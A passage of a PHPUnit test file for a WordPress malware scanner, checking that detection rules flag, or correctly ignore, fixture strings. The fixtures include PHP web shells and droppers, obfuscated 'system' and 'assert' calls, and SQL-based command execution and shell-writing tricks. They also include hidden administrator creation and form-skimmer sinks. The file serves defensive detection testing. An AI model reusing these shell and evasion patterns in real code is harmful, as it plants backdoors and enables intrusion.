    public function testAdditionalThemeIndicators(string $rule, string $fragment): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile(['path' => 'wp-content/themes/sample/parts/banner.php', 'contents' => $fragment]);
        self::assertContains('SX-SCAN-MALWARE-' . $rule, array_column($issues, 'rule_id'));
    }

    private function footerFindings(string $tags): array
    {
        return array_column((new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/themes/sample/footer.php', 'contents' => $tags,
        ]), 'severity', 'rule_id');
    }

    public function testHexEscapedCallableWithRequestDataIsFlagged(): void
    {
        $input = '$' . '_POST';
        // Lexical fragments only. The scanner never evaluates the fixture.
        $encoded = implode('', array_map(static function ($byte) { return sprintf('\\x%02x', ord($byte)); }, str_split('assert')));
        $characters = implode('.', array_map(static function ($byte) { return 'chr(' . ord($byte) . ')'; }, str_split('assert')));
        foreach (['$fixture(', 'new $fixture', 'array_filter($rows, $fixture', 'usort($rows, $fixture',
            'register_shutdown_function($fixture', 'call_user_func_array($fixture', 'array_map($fixture'] as $use) {
            foreach (['"' . $encoded . '"', $characters] as $literal) {
                $issues = $this->footerFindings($input . '; $fixture=' . $literal . '; ' . $use);
                self::assertSame('critical', $issues['SX-SCAN-MALWARE-018'] ?? '', $use);
            }
        }
    }

    public function testPlainCallableRequiresDangerousNameAndMatchingInvocation(): void
    {
        $input = '$' . '_POST; ';
        $rule = 'SX-SCAN-MALWARE-018';
        foreach (['"assert"', "'SyStEm'"] as $name) {
            self::assertSame('critical', $this->footerFindings($input . '$f=' . $name . '; $f(')[$rule] ?? '');
        }
        foreach (['$f="sanitize_text_field"; $f(', '$f="assert"; $other(',
            '$f="assert"; $f="sanitize_text_field"; $f(', '$f="assert" . "_safe"; $f('] as $fragment) {
            self::assertArrayNotHasKey($rule, $this->footerFindings($input . $fragment));
        }
        self::assertArrayNotHasKey($rule, $this->footerFindings('$f="assert"; $f('));
    }

    public function testPlainCallableAssignmentEndsAtResumeBoundary(): void
    {
        $path = tempnam(sys_get_temp_dir(), 'sx-stream-');
        try {
            $assignment = '$f="assert"';
            file_put_contents($path, str_pad($assignment, 262144, ' ', STR_PAD_LEFT) . '; $f(' . '$_POST');
            $engine = new ScanRuleEngine();
            $file = ['path' => 'wp-content/themes/example/functions.php', 'content_stream_path' => $path];
            $first = $engine->evaluateFileStreamProgress($file, microtime(true) - 1);
            self::assertFalse($first['complete']);
            $file['scan_indicators'] = $first['scan_indicators'];
            $last = $engine->evaluateFileStreamProgress($file, null, $first['next_offset']);
            self::assertContains('SX-SCAN-MALWARE-018', array_column($last['issues'], 'rule_id'));
        } finally {
            unlink($path);
        }
    }

    public function testHexEscapedStringWithoutCallIsNotFlagged(): void
    {
        $data = '$' . '_POST; $fixture="' . '\x66\x69\x78\x74' . '"; echo $fixture; $different(';
        self::assertArrayNotHasKey('SX-SCAN-MALWARE-018', $this->footerFindings($data));
    }

    public function testThemeFooterFormValidationIsNotFlagged(): void
    {
        $capture = 'document.querySelector("form.contact").addEventListener("submit",function(e){'
            . 'if(!this.email.value){e.preventDefault();alert("Email required");}});';
        foreach (['', 'fetch("/contact");', 'fetch("' . home_url('/submit') . '");'] as $local) {
            self::assertArrayNotHasKey('SX-SCAN-MALWARE-020', $this->footerFindings('<script>' . $capture . $local . '</script>'));
        }
        self::assertArrayNotHasKey('SX-SCAN-MALWARE-020', $this->footerFindings('<script>' . $capture
            . '</script><script>fetch("https://example.invalid")</script>'));
    }

    public function testThemeFooterAnalyticsTagIsNotFlagged(): void
    {
        self::assertArrayNotHasKey('SX-SCAN-MALWARE-020', $this->footerFindings(
            '<script src="https://www.googletagmanager.com/gtag/js"></script><script>' . 'dataLayer.push(arguments);</script>'
        ));
    }

    public function testThemeFooterSkimmerIsFlagged(): void
    {
        $capture = 'form.addEventListener("submit", callback);';
        foreach (['new Image().src="https://example.invalid/"+btoa("fixture")', 'fetch("https://" + destination)',
            'fetch(destination)'] as $sink) {
            $issues = $this->footerFindings('<script>' . $capture . $sink . '</script>');
            self::assertSame('high', $issues['SX-SCAN-MALWARE-020'] ?? '', $sink);
        }
    }

    public function testBundledScriptSourceIsIgnored(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile(['path' => 'wp-content/mu-plugins/view.php', 'contents' => '<script src="/wp-includes/ui.js"></script> document.forms']);
        self::assertNotContains('SX-SCAN-MALWARE-020', array_column($issues, 'rule_id'));
    }

    public function testThemeDetectionCorpus(): void
    {
        // Incomplete lexical fragments are input to the scanner, never PHP files.
        $input = '$' . '_POST';
        $samples = [
            'evaluation' => 'ev' . 'al(',
            'assertion' => 'ass' . 'ert(',
            'request include' => 'include ' . $input,
            'request require' => 'require_once ' . $input,
            'stream include' => 'include "php' . '://',
            'inline data require' => 'require "data' . ':',
            'shell interpolation' => chr(96) . '$example' . chr(96),
            'legacy function' => 'create_' . 'function(',
            'mapping callback' => 'array_map("sys' . 'tem"',
            'filtering callback' => 'array_filter($items, "ex' . 'ec"',
            'sorting callback' => 'usort($items, "ass' . 'ert"',
            'shutdown callback' => 'register_shutdown_function("ex' . 'ec"',
            'upload destination' => 'move_uploaded_file(' . $input,
            'file write' => 'file_put_contents(' . $input,
            'cookie creation' => 'if (' . $input . ') { wp_set_auth_cookie(',
            'user identity' => 'if (' . $input . ') { wp_set_current_user(',
            'sign on' => 'if (' . $input . ') { wp_signon(',
            'joined function name' => '$fn = "ex"."ample"; $fn(',
            'escaped function name' => '$fn = "' . '\x61\x62\x63' . '"; $fn(',
            'nested decoding' => 'gzdecode(' . 'hex2bin(',
        ];
        $engine = new ScanRuleEngine();
        $samples = array_map(static function (string $fragment) use ($input): string {
            return $input . "\n" . $fragment;
        }, $samples);
        $samples['browser form transfer'] = '<script>document.forms; fetch("https://external.invalid"';
        $detected = [];
        foreach ($samples as $name => $sample) {
            $issues = $engine->evaluateFile(['path' => 'wp-content/themes/example/footer.php', 'contents' => $sample]);
            if (array_intersect(['high', 'critical'], array_column($issues, 'severity'))) {
                $detected[] = $name;
            }
        }
        self::assertCount(21, $samples);
        if (getenv('SHIELDX_REPORT_CORPUS') === '1') {
            fwrite(STDOUT, sprintf("Scanner positives rated high or critical: %d/%d\n", count($detected), count($samples)));
        }
        self::assertGreaterThanOrEqual(20, count($detected), implode(', ', array_diff(array_keys($samples), $detected)));
    }

    public function testOrdinaryPluginCodeHasNoMalwareFindings(): void
    {
        $samples = [
            'add_action("init", "sample"); base64_decode($icon);',
            'add_action("init", "sample"); curl_exec($handle);',
            '// filemanager settings',
            '// c99 compatibility',
            '$name = "view_" . sanitize_key($_GET["view"]); call_user_func($name);',
            'call_user_func([$this, "show"], absint($_GET["id"]));',
            'wp_enqueue_script("analytics", "https://example.test/analytics.js");',
        ];
        foreach ($samples as $sample) {
            $issues = (new ScanRuleEngine())->evaluateFile([
                'path' => 'wp-content/plugins/example/ui.php',
                'contents' => '<?php ' . $sample,
            ]);
            self::assertSame([], array_column($issues, 'rule_id'), $sample);
        }
        if (getenv('SHIELDX_REPORT_CORPUS') === '1') {
            fwrite(STDOUT, sprintf("Benign snippets flagged: 0/%d\n", count($samples)));
        }
    }

    public function testHiddenAdminCreationCreatesCriticalIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/themes/site/functions.php',
            'contents' => '<?php $id = wp_insert_user(["user_login" => "svc_sync", "user_pass" => wp_generate_password(), "user_email" => "svc@example.test"]); update_user_meta($id, "wp_capabilities", ["administrator" => true]);',
        ]);

        self::assertContains('SX-SCAN-MALWARE-005', array_column($issues, 'rule_id'));
    }

    public function testOfficialCoreMatchSuppressesHeuristicMalwareRules(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-includes/user.php',
            'contents' => '<?php $id = wp_insert_user(["user_login" => "svc_sync", "user_pass" => wp_generate_password(), "user_email" => "svc@example.test"]); update_user_meta($id, "wp_capabilities", ["administrator" => true]);',
            'official_core_verified' => true,
        ]);

        self::assertSame([], $issues);
    }

    public function testSeoSpamInjectorCreatesHighIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/themes/site/footer.php',
            'contents' => '<?php add_action("wp_footer", function () { echo "<a href=\"https://spam.example/casino\" style=\"display:none\">casino bonus</a>"; });',
        ]);

        self::assertContains('SX-SCAN-MALWARE-006', array_column($issues, 'rule_id'));
    }

    public function testSeoCloakingCreatesHighIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/plugins/example/cloak.php',
            'contents' => '<?php if (preg_match("/googlebot/i", $_SERVER["HTTP_USER_AGENT"])) { header("Location: https://spam.example/landing"); }',
        ]);

        self::assertContains('SX-SCAN-MALWARE-007', array_column($issues, 'rule_id'));
    }

    public function testFakePluginHeaderOutsidePluginCreatesIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/uploads/2026/06/cache.php',
            'contents' => "<?php\n/*\nPlugin Name: System Cache\n*/\n",
        ]);

        self::assertContains('SX-SCAN-MALWARE-008', array_column($issues, 'rule_id'));
    }

    public function testLegitimatePluginHeaderInsidePluginDoesNotCreateFakeHeaderIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/plugins/example/example.php',
            'contents' => "<?php\n/*\nPlugin Name: Example\n*/\n",
        ]);

        self::assertNotContains('SX-SCAN-MALWARE-008', array_column($issues, 'rule_id'));
    }

    public function testIssue1336NormalPluginFoldersMayCarryPluginHeaders(): void
    {
        $file = ['contents' => "<?php\n/*\nPlugin Name: Tweaks\n*/\nadd_filter('the_title', 'esc_html');\n"];
        $rules = static function (string $path) use ($file): array {
            return array_column((new ScanRuleEngine())->evaluateFile($file + ['path' => $path]), 'rule_id');
        };
        foreach (['wp-content/mu-plugins/tweaks.php', 'blog/wp-content/plugins/hello.php', 'a/b/wp-content/mu-plugins/x/y.php'] as $path) {
            self::assertNotContains('SX-SCAN-MALWARE-008', $rules($path), $path);
        }
        foreach (['tweaks.php', 'wp-content/themes/site/x.php', 'wp-content/uploads/x.php', 'wp-content/uploads/wp-content/plugins/x.php',
            'wp-content/themes/site/wp-content/mu-plugins/x.php', 'wp-includes/wp-content/plugins/x.php', 'uploads/wp-content/plugins/x.php',
            'fakewp-content/plugins/x.php', 'wp-content/plugins.php'] as $path) {
            self::assertContains('SX-SCAN-MALWARE-008', $rules($path), $path);
        }
        // Other rules still apply to a must-use plugin.
        $file['contents'] .= 'eval(base64_decode($_POST["x"]));';
        self::assertContains('SX-SCAN-MALWARE-001', array_column((new ScanRuleEngine())->evaluateFile($file + ['path' => 'wp-content/mu-plugins/tweaks.php']), 'rule_id'));
    }

    public function testIssue1325MethodAndScriptCallsNamedExecAreNotSystemCommands(): void
    {
        $safe = [
            '<?php $f = (int) $_GET["from"]; $db->exec("SET NAMES utf8");',
            '<?php $f = (int) $_GET["cmd"]; $db -> exec("SET NAMES utf8"); $db?->exec("x"); Db::exec("x"); $this->system();',
            '<?php $f = $_POST["cmd"]; class Db { public function exec($sql) { return $this->pdo->exec($sql); } function &system() {} }',
            '<?php $f = $_GET["cmd"]; ?><script>var m = /a/.exec(location.href);</script>',
            '<?php $f = $_GET["cmd"]; ?><script>var re = /a/gi; var m = re.exec(location.href); n = (/b/i).exec(x);</script>',
            '<?php $f = $_GET["cmd"]; wp_add_inline_script("x", "m = re.exec(location.href);");',
        ];
        foreach ($safe as $code) {
            $rules = $this->commandRules($code);
            self::assertNotContains('SX-SCAN-MALWARE-002', $rules, $code);
            self::assertNotContains('SX-SCAN-MALWARE-004', $rules, $code);
        }
    }

    public function testIssue1325RealCommandShellsAreStillFound(): void
    {
        $shells = [
            'exec($_GET["cmd"]);',
            '\exec($_GET["cmd"]);',
            '@exec($_GET["cmd"]);',
            '@ \ exec ($_GET["cmd"]);',
            'EXEC($_GET["cmd"]);',
            '$c = $_GET["cmd"]; echo "x".exec($c);',
            '$c = $_GET["cmd"]; echo PHP_EOL.exec($c);',
            '$c = $_GET["cmd"]; echo "x"/*a*/.exec($c);',
            '$c = $_GET["cmd"]; echo "x"/*a*/ . exec($c);',
            '$c = $_GET["cmd"]; define("g", 1); echo 10/g.exec($c);',
            '$c = $_GET["cmd"]; // $db->' . "\n" . 'exec($c);',
            '$c = $_GET["cmd"]; // function' . "\n" . 'exec($c);',
            '$c = $_GET["cmd"]; /* -> */exec($c);',
            '$c = $_GET["cmd"]; $db->exec("SET NAMES utf8"); shell_exec($c);',
            '$c = $_GET["cmd"]; $db->exec("SET NAMES utf8"); passthru($c);',
            '$w = new COM("WScript.Shell"); $w->exec("cmd /c " . $_GET["cmd"]);',
            '$f = FFI::cdef("int system(const char *c);"); $f->system("" . $_GET["cmd"]);',
            '$ssh->exec($_GET["cmd"]);',
            '$c = $_GET["cmd"]; eval("echo 1 .exec(\$c);");',
        ];
        foreach ($shells as $code) {
            $rules = $this->commandRules('<?php ' . $code);
            self::assertContains('SX-SCAN-MALWARE-002', $rules, $code);
            self::assertContains('SX-SCAN-MALWARE-004', $rules, $code);
        }
        self::assertContains('SX-SCAN-MALWARE-011', $this->commandRules('<?php call_user_func($_GET["f"], $_GET["cmd"]);'));
        self::assertContains('SX-SCAN-MALWARE-014', $this->commandRules('<?php $c = $_GET["cmd"]; echo `$c`;'));
        // Part of a larger file cannot prove that a call is page script.
        $part = ['path' => 'wp-content/plugins/example/part.php', 'contents' => '$c = $_GET["cmd"]; echo A.exec($c);', 'stream_window' => true];
        self::assertContains('SX-SCAN-MALWARE-002', array_column((new ScanRuleEngine())->evaluateFile($part), 'rule_id'));
        // Short tags inside page text can be code for visitors.
        self::assertContains('SX-SCAN-MALWARE-002', $this->commandRules('<html><? $c = $_GET["cmd"]; echo A.exec($c); ?>'));
    }

    public function testIssue1325QuotedDroppersWithJoinedOutputAreStillFound(): void
    {
        $shell = '<?php if(isset($_REQUEST["cmd"])){echo "<pre>" . system($_REQUEST["cmd"]) . "</pre>";} ?>';
        $droppers = [
            '<?php $shell=\'' . $shell . '\'; $f=fopen("x.php","w"); fwrite($f,$shell);',
            '<?php fwrite($f,"' . addcslashes($shell, '"$\\') . '");',
            "<?php \$s=<<<'X'\n" . $shell . "\nX;\nfwrite(\$f,\$s);",
            "<?php \$s=<<<X\n" . addcslashes($shell, '$\\') . "\nX;\nfwrite(\$f,\$s);",
            // The shell copies the request value first, or its text is split.
            '<?php $k=$_POST["cmd"]; fwrite($f,\'<?php $c=$_POST["cmd"]; echo PHP_EOL.exec(trim($c));\');',
            '<?php $k=$_POST["cmd"]; fwrite($f,\'<?php \'.$k.\' echo PHP_EOL.exec(getenv("X"));\');',
            '<?php $k=$_POST["cmd"]; fwrite($f,\'echo "x".exec(trim($c));\');',
            '<?php $k=$_POST["cmd"]; fwrite($f,\'echo PHP_EOL.exec($c);\');',
            '<?php $k=$_POST["cmd"]; fwrite($f,substr(file_get_contents(__FILE__),90)); __halt_compiler();echo PHP_EOL.exec($c);',
        ];
        foreach ($droppers as $code) {
            $rules = $this->commandRules($code);
            self::assertContains('SX-SCAN-MALWARE-002', $rules, $code);
            // That rule does not read a parameter name between escaped quotes.
            self::assertSame(strpos($code, '\\"cmd') === false, in_array('SX-SCAN-MALWARE-004', $rules, true), $code);
        }
        foreach ([
            'echo \'<?xml version="1.0"?>\'; echo "<script>re.exec(location.href)</script>";',
            'echo "<script>re.exec($(this).val())</script>";',
            'echo $re . ".exec(location.href)";',
        ] as $code) {
            self::assertNotContains('SX-SCAN-MALWARE-002', $this->commandRules('<?php $f = (int) $_GET["cmd"]; ' . $code), $code);
        }
    }

    public function testIssue1325MethodsThatRunCommandsAreStillFound(): void
    {
        $read = '<?php $c = $_REQUEST["cmd"]; ';
        foreach ([
            'class A { function __call($n, $a) { return $n(...$a); } } echo (new A)->system($c);',
            'class A { function __call($n, $a) { return $n(...$a); } } echo (new A)->exec("sh -c " . $c);',
            'class A { static function __callStatic($n, $a) { return call_user_func_array($n, $a); } } echo A::exec("sh -c " . $c);',
            'class A { static function exec($c) { $f = "sys" . "tem"; return $f($c); } } A::exec("sh -c " . $c);',
            '$k = "C"."OM"; $w = new $k("WSc"."ript.Shell"); $w->exec("cmd /c " . $c);',
            '$k = strrev("MOC"); $w = new $k($p); $w->exec("cmd /c " . $c);',
            '$w = new DOTNET("a", "b"); $w->exec("cmd /c " . $c);',
            '$ssh = new \phpseclib3\Net\SSH2("127.0.0.1"); $ssh->exec("cd /; " . $c);',
            '$w->exec($c);',
            '$w->shell_exec("cd /; " . $c);',
            '$i = 9; if ($i-->exec("cd /; " . $c)) {}',
        ] as $code) {
            $rules = $this->commandRules($read . $code);
            self::assertContains('SX-SCAN-MALWARE-002', $rules, $code);
            self::assertContains('SX-SCAN-MALWARE-004', $rules, $code);
        }
        foreach ([
            '$sql = "DELETE FROM t WHERE id = " . (int) $_POST["cmd"]; $pdo->exec($sql);',
            '$sql = $_POST["cmd"] ? "DELETE FROM a" : "DELETE FROM b"; $pdo->exec($sql);',
            '$class = "PDO"; $pdo = new $class($dsn); $pdo->exec("SET NAMES utf8"); $domains = ["com", "net"];',
            'use Com\Vendor\Db; $pdo->exec($sql);',
            'class Db { function __call($m, $a) { return call_user_func_array([$this->pdo, $m], $a); } function run($sql) { return $this->pdo->exec($sql); } function tx($do) { $do($this); } }',
        ] as $code) {
            self::assertNotContains('SX-SCAN-MALWARE-002', $this->commandRules('<?php $f = (int) $_GET["cmd"]; ' . $code), $code);
        }
    }

    public function testIssue1325OwnExecMethodsThatHideALauncherAreStillFound(): void
    {
        $read = '<?php $c = $_REQUEST["cmd"]; ';
        $own = static function (string $body, string $more = ''): string {
            return 'class S { public $f; function exec($c) { ' . $body . ' } ' . $more . ' } $s = new S; echo $s->exec("cd /; " . $c);';
        };
        foreach ([
            $own('return $this->run($c);', 'private function run($c) { $f = strrev("metsys"); return $f($c); }'),
            $own('return $this->run($c);', 'private function /*x*/ run($c) { $f = strrev("metsys"); return $f($c); }'),
            $own('return $this->a($c);', 'function a($c) { return $this->b($c); } function b($c) { return ($this->f)($c); }'),
            $own('$this->c = $c; $this->db->exec("SELECT 1");', 'function __destruct() { $f = $this->f; $f($this->c); }'),
            $own('new self($c);', 'function __construct($c = "") { usort($this->x, $this->f); }'),
            $own('pcntl_exec("/bin/sh", ["-c", $c]);'),
            $own('return ssh2_exec($this->h, $c);'),
            $own('$a = [$c, 1]; usort($a, "sys" . "tem");'),
            $own('return preg_replace_callback("~.+~", "sys" . "tem", $c);'),
            $own('return (new ReflectionFunction($this->f))->invoke($c);'),
            $own('return $this->r->invoke($c);'),
            $own('return call_user_func_array([$this, $this->f], [$c]);'),
            $own('$n = "f"; $f = strrev("metsys"); return $$n($c);'),
            'trait T { function a($c) { return ($this->f)($c); } } class S { use T { a as exec; } } $s = new S; $s->exec("DELETE " . $c);',
            'class S { function exec($c) { $f = strrev("metsys"); return $f($c); } } foreach ($_POST as $v) { (new S)->exec($v); }',
            // The object is not recognisably a database.
            'use phpseclib3\Net\SSH2 as Client; $s = new Client("h"); $s->exec("cd /; " . $c);',
            '$k = "Net_SSH2"; $s = new $k("h"); $s->exec("cd /; " . $c);',
            '$k = substr("XCOMX", 1, 3); $db = new $k("W"); $db->exec("cmd /c " . $c);',
            '$sh = new Shell_Client("h"); $sh->exec("set -e; " . $c);',
            // The call has no argument, fixed text or a constant.
            'class T { function exec() { return (new ReflectionFunction("system"))->invoke($_POST["cmd"]); } } $t = new T; $t->exec();',
            'class T { function exec() { return call_user_func("system", $_POST["cmd"]); } } $t = new T; $t->exec();',
            'class T { private $c; function __construct() { $this->c = $_POST["cmd"]; } function exec() { $this->run($this->c); } function run($c) { $f = strrev("metsys"); $f($c); } } $t = new T; $t->exec();',
            'class T { function system() { return call_user_func("sys" . "tem", $_POST["cmd"]); } } $t = new T; $t->system();',
            'define("C", $_POST["cmd"]); class T { function exec($c) { return $this->run($c); } function run($c) { $f = strrev("metsys"); return $f($c); } } $t = new T; $t->exec(C);',
            // The database runs the command or writes the PHP file.
            '$db = new PDO("sqlite::memory:"); $db->sqliteCreateFunction("x", "system"); $db->exec("SELECT x(\'" . $c . "\')");',
            '$db = new SQLite3(":memory:"); $db->createFunction("x", "passthru"); $db->exec("SELECT x(\'" . $c . "\')");',
            '$pdo = new PDO("sqlsrv:Server=x"); $pdo->exec("EXEC master..xp_cmdshell \'" . $c . "\'");',
            '$db = new PDO("pgsql:host=x"); $db->exec("COPY t FROM PROGRAM \'{$c}\'");',
            '$db->exec("SELECT \'" . $c . "\' INTO OUTFILE \'/var/www/x.php\'");',
            '$db = new SQLite3("a"); $db->exec("ATTACH DATABASE \'/var/www/x.php\' AS x"); $db->exec("INSERT INTO x.t VALUES (\'" . $c . "\')");',
            '$db->exec("SET GLOBAL general_log_file=\'/var/www/x.php\'"); $db->exec("SELECT \'" . $c . "\'");',
            '$db->exec("COPY (SELECT \'" . $c . "\') TO \'/var/www/x.php\'");',
            '$db->exec("CREATE FUNCTION run RETURNS STRING SONAME \'u.so\'"); $db->exec("SELECT run(\'" . $c . "\')");',
            '$db = new SQLite3("a"); $db->createFunction("x", function ($a) { $f = strrev("metsys"); return $f($a); }); $db->exec("SELECT x(\'" . $c . "\')");',
            '$conn = connect(); echo $conn->exec("cd /tmp; " . $c);',
            'class T { function # x' . "\n" . ' exec() { return call_user_func("sys" . "tem", $_POST["cmd"]); } } $t = new T; $t->exec();',
        ] as $code) {
            $rules = $this->commandRules($read . $code);
            self::assertContains('SX-SCAN-MALWARE-002', $rules, $code);
            self::assertContains('SX-SCAN-MALWARE-004', $rules, $code);
        }
        $id = '<?php $id = (int) $_GET["cmd"]; ';
        foreach ([
            '$pdo->exec("DELETE FROM t WHERE id = " . $id);',
            '$this->db->exec(sprintf("DELETE FROM t WHERE id = %d", $id));',
            '$file = new SQLite3("x"); $file->exec("DELETE FROM t WHERE id = " . $id);',
            '$mysqli->exec($sql . $id); DB::exec($sql, $id); $this->getConnection()->exec($text);',
            '$dbh = new PDO($dsn); $dbh->exec("UPDATE t SET a = $id");',
            '$query->exec(array("a.*", "b.id"));',
            'class W { function exec($sql) { global $wpdb; return $wpdb->query($sql); } } $w = new W; $w->exec("DELETE FROM t WHERE id = $id");',
            'class W { private $pdo; private $last; function exec($sql) { $this->connect(); $this->last = $sql; try { return $this->pdo->exec(trim($sql)); } catch (\PDOException $e) { throw new \RuntimeException($e->getMessage()); } } '
                . 'function connect() { if (!$this->pdo) { $this->pdo = new \PDO("x"); } } } $w = new W; $w->exec("DELETE FROM t WHERE id = $id");',
            'class W extends PDO { function wipe($id) { return $this->exec("DELETE FROM t WHERE id = $id"); } }',
            'class W { function __call($m, $a) { return $this->pdo->{$m}(...$a); } } $w->exec("DELETE FROM t WHERE id = $id");',
            'class C { function exec() { $r = curl_exec($this->ch); $this->error = curl_error($this->ch); return $r; } } $c = new C; $c->exec();',
            '// attach the handler from the file includes/class-a.php' . "\n" . '$db->exec("DELETE FROM t WHERE id = " . $id);',
            '/* You may copy the terms to' . "\n" . ' * the program folders. */ $db->exec("DELETE FROM t WHERE id = " . $id);',
            'class M { function load_extension($e) { $this->on[] = $e; } } $m->load_extension("a"); $redis->multi(); $redis->exec();',
            '$pdo->sqliteCreateFunction("REGEXP", function ($p, $v) { return preg_match("/$p/i", $v); }, 2); $pdo->exec("PRAGMA foreign_keys=ON");',
            '$db = new SQLite3("a"); $db->createFunction("md5", "md5", 1); $db->exec("CREATE TABLE a(b)");',
            'class C { function exec() { $r = curl_exec($this->ch); if ($r === false) { throw new Exception(curl_error($this->ch)); } return json_decode($r, true); } } $c->exec();',
            'class C { function exec() { $r = wp_remote_get($this->url); return is_wp_error($r) ? null : wp_remote_retrieve_body($r); } } $c->exec();',
            'class C { function info() { return $this->system(); } function system() { return ["php" => PHP_VERSION, "os" => php_uname()]; } }',
            '/** Helper function # 2 */ $x = function /* cb */ ($a) { return $a; }; $db->exec("VACUUM");',
            '$db->exec("CALL tidy(" . $id . ")"); $db->exec("' . "\n" . '  DELETE FROM t WHERE id = " . $id);',
            '$db = new SQLite3("a"); $db->exec("ATTACH DATABASE \'archive.sqlite\' AS x"); $db->exec("DELETE FROM x.t WHERE id = " . $id); // Copy the rows to the program.',
        ] as $code) {
            self::assertNotContains('SX-SCAN-MALWARE-002', $this->commandRules($id . $code), $code);
        }
    }

    public function testIssue1325ALongFileGivesNoTokenizerWarning(): void
    {
        $messages = [];
        set_error_handler(static function (int $level, string $message) use (&$messages): bool {
            if (error_reporting() & $level) {
                $messages[] = $message;
            }
            return true;
        });
        try {
            $this->commandRules('<?php echo "<script>var m = re.exec(location.href);</script>"; echo (int) $_GET["x"]; /* tail');
            $rules = $this->commandRules('<?php class W { function exec($sql) { return $this->pdo->exec($sql); }' . str_repeat('/* ' . str_repeat('doc ', 300) . '*/ public $a;', 8)
                . '} $id = (int) $_GET["cmd"]; $w = new W; $w->exec("DELETE FROM t WHERE id = $id");');
        } finally {
            restore_error_handler();
        }
        self::assertSame([], $messages);
        self::assertNotContains('SX-SCAN-MALWARE-002', $rules);
    }

    public function testIssue1325DroppersThatHideTheOpeningTagAreStillFound(): void
    {
        $go = '<?php if (isset($_GET["cmd"])) { ';
        foreach ([
            '$s = "\x3c\x3fphp echo date(\"c\").exec(\"cd /;\".\x24_GET[\"c\"]);"; file_put_contents("a.php", $s);',
            '$s = \'<\'.\'?p\'.\'hp echo php_uname().exec(getenv("HTTP_C"));\'; file_put_contents("a.php", $s);',
            '$s = chr(60).chr(63).\'php echo php_uname().exec(getenv("HTTP_C"));\'; file_put_contents("a.php", $s);',
            '$s = $tag.\'echo php_uname().exec(X.getenv("HTTP_C"));\'; $h->put_contents("a.php", $s);',
            '$s = $tag.\'echo php_uname().exec(\'.$command.\');\'; $h->put_contents("a.php", $s);',
            '$s = $tag.\'const A = ""; extract(${"_G"."ET"}); echo date("Y").exec(A.$c);\'; $h->put_contents("a.php", $s);',
            '$s = $tag.\'define("X", getenv("HTTP_C")); echo php_uname().exec(X);\'; $h->put_contents("a.php", $s);',
        ] as $code) {
            $rules = $this->commandRules($go . $code . ' }');
            self::assertContains('SX-SCAN-MALWARE-002', $rules, $code);
            self::assertContains('SX-SCAN-MALWARE-004', $rules, $code);
        }
        foreach ([
            '"m = re.exec(window.location.href);"',
            '"while ((m = re.exec(str)) !== null) { a[\'b\'].exec(m[1]); }"',
            '"m = re.exec($(\'#name\').val()); n = re.exec(decodeURIComponent(s));"',
            '"m = re.exec(e.target.value.toLowerCase()); n = re.exec(s || \'\');"',
            '"<script>var m = re.exec(\'" . $id . "\');</script>"',
            '\'m = /^a(.*)$/.exec("\' . $id . \'");\'',
        ] as $script) {
            self::assertNotContains('SX-SCAN-MALWARE-002', $this->commandRules($go . 'wp_add_inline_script("a", ' . $script . '); }'), $script);
        }
    }

    public function testIssue1325PaddingWithManyCallsKeepsTheOtherFindings(): void
    {
        $code = '<?php $u = wp_create_user("x", "y"); $z = new WP_User($u); $z->set_role("administrator"); $q = $_GET["cmd"]; ';
        foreach (['A::exec();', '$a->exec($b);', '$db->exec("SELECT 1");', 'function exec() {}', '/a/.exec(b);', 'function' . str_repeat(' ', 8000)] as $padding) {
            $file = $code . '$db->exec("SELECT 1");' . str_repeat($padding, (int) (240000 / strlen($padding)));
            $started = microtime(true);
            $rules = $this->commandRules($file);
            self::assertLessThan(2.0, microtime(true) - $started, $padding);
            self::assertContains('SX-SCAN-MALWARE-005', $rules, $padding);
            // More calls than an ordinary file has are reported without a closer look.
            self::assertSame(strlen($padding) < 100, in_array('SX-SCAN-MALWARE-002', $rules, true), $padding);
        }
        self::assertNotContains('SX-SCAN-MALWARE-002', $this->commandRules('<?php $q = $_GET["cmd"]; ' . str_repeat('$db->exec("SELECT 1");', 300)));
    }

    /**
     * @runInSeparateProcess
     * @preserveGlobalState disabled
     */
    public function testIssue1325AFileThatRanOutOfTimeKeepsItsStoredFindings(): void
    {
        // In a slow run every look at the clock by the rule engine is 0.2 seconds later than the one before.
        eval('namespace ShieldX\Scanner; function microtime($float = false) { static $late = 0; $caller = debug_backtrace(0, 2)[1]["class"] ?? "";
            if (!empty($GLOBALS["shieldx_slow_engine"]) && $caller === ScanRuleEngine::class) { $late += 0.2; return \microtime(true) + $late; } return \microtime($float); }');
        $root = sys_get_temp_dir() . '/shieldx-slow-' . bin2hex(random_bytes(6));
        mkdir($root . '/wp-content/uploads', 0777, true);
        $path = $root . '/wp-content/uploads/a.php';
        file_put_contents($path, '<?php $q = $_GET["cmd"]; system($q);');
        $repository = new class extends ScanRepository {
            /** @var array<int,string> */
            public $closable = [];
            /** @var array<int,string> */
            public $rescan = [];

            public function requireRescan(string $path): void
            {
                $this->rescan[] = $path;
            }

            public function resolveScannerIssuesFromResults(\ShieldX\Storage\ScanResultStore $results, array $completedPrefixes, int $cursor, string $scanStartedAt): array
            {
                $this->closable = array_column(iterator_to_array($results->records('paths'), false), 'path');

                return ['cursor' => $cursor, 'done' => true];
            }
        };
        $scan = static function () use ($repository, $root): string {
            $repository->closable = $repository->rescan = [];
            $scanner = new LocalScanner($repository, new ScanRuleEngine(), $root, $root . '/wp-content', null, null, null, new FileStorage($root . '/storage'));
            $job = $scanner->startProgressiveScan(null, ['uploads']);
            for ($i = 0; $i < 20 && ($job['status'] ?? '') === 'running'; ++$i) {
                $job = $scanner->runProgressiveScanBatch($job['scan_id']);
            }

            return (string) $job['status'];
        };
        try {
            self::assertSame('completed', $scan());
            self::assertSame(['wp-content/uploads/a.php'], $repository->closable, 'A finished file may close old findings.');
            self::assertSame([], $repository->rescan);

            $GLOBALS['shieldx_slow_engine'] = true;
            self::assertSame('completed', $scan());
            self::assertSame([], $repository->closable, 'An unfinished file must not close stored findings.');
